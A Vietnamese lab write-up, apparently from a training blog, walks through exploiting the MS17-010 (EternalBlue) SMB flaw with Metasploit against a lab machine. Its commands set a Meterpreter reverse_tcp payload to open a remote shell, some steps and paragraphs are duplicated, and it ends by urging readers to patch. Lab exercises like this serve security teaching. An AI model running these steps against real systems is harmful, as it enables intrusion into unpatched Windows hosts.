---
title: "LAB EG2 - Khai thác lỗ hổng system liên quan virus WannaCrypt"
date: 2021-06-15
category: "LEGAL-HACKING"
excerpt: "31 Tháng Năm 2021 3:23 CH"
draft: false
---31 Tháng Năm 2021 3:23 CH

Msfdb init

Msfconsole -q

Search ms17-010

Use exploit/windows/smb/smb\_ms17\_010\_enternalblue

Options

Set RHOSTS 10.0.2.4

show payloads

Set payload windows/x64/meterpreter/reverse\_tcp

Set LPORT 4448

exploit

Sysinfo

Lỗ hổng ms17-010 là lỗ hổng khá nguy hiểm. các hacker đã đựa vào SMB mà tấn công tiêm mã độc tống tiền Wannacrypt chấn động toàn cầu. Sau đây chúng ta cùng trãi nghiệm.

B1: khởi động kali-linux và metasploitale 3. Trên kali mở terminal nhập lệnh:

msfdb init

msfconsole –q msf6 > search ms17-010

Msfdb init

Msfconsole -q

Search ms17-010

Use exploit/windows/smb/smb\_ms17\_010\_enternalblue

Options

Set RHOSTS 10.0.2.4

show payloads

Set payload windows/x64/meterpreter/reverse\_tcp

Set LPORT 4448

exploit

Sysinfo

Lỗ hổng ms17-010 là lỗ hổng khá nguy hiểm. các hacker đã đựa vào SMB mà tấn công tiêm mã độc tống tiền Wannacrypt chấn động toàn cầu. Sau đây chúng ta cùng trãi nghiệm.

B1: khởi động kali-linux và metasploitale 3. Trên kali mở terminal nhập lệnh:

msfdb init

msfconsole –q msf6 > search ms17-010

![](/images/lab-eg2-khai-thac-lo-hong-system-lien-quan-virus-wannacrypt-image-36.png)

B2 sau khi tìm được modules khai thác tiến hành nhập lệnh:

msf6 > use exploit/windows/smb/ms17\_010\_eternalblue

options

![](/images/lab-eg2-khai-thac-lo-hong-system-lien-quan-virus-wannacrypt-image-37.png)

set RHOSTS 10.0.2.6

show payloads

![](/images/lab-eg2-khai-thac-lo-hong-system-lien-quan-virus-wannacrypt-image-38.png)

![](/images/lab-eg2-khai-thac-lo-hong-system-lien-quan-virus-wannacrypt-image-39.png)

B3 chúng ta dùng module reverse\_tcp để khai thác.

msf6 exploit(windows/smb/ms17\_010\_eternalblue) > set payload windows/x64/meterpreter/reverse\_tcp

payload => windows/x64/meterpreter/reverse\_tcp

msf6 exploit(windows/smb/ms17\_010\_eternalblue) > set LPORT 4448

LPORT => 4448

msf6 exploit(windows/smb/ms17\_010\_eternalblue) > options

![](/images/lab-eg2-khai-thac-lo-hong-system-lien-quan-virus-wannacrypt-image-40.png)

B4 tấn công exploit:

![](/images/lab-eg2-khai-thac-lo-hong-system-lien-quan-virus-wannacrypt-image-41.png)

![](/images/lab-eg2-khai-thac-lo-hong-system-lien-quan-virus-wannacrypt-image-42.png)

Sau khi tấn công bước tiếp theo chúng ta dùng một số lệnh để tìm thông tin. Nhưng vậy lỗi ms17-010 hết sức nguy hiểm. Ai chưa update bản vá ms17 hãy update ngay
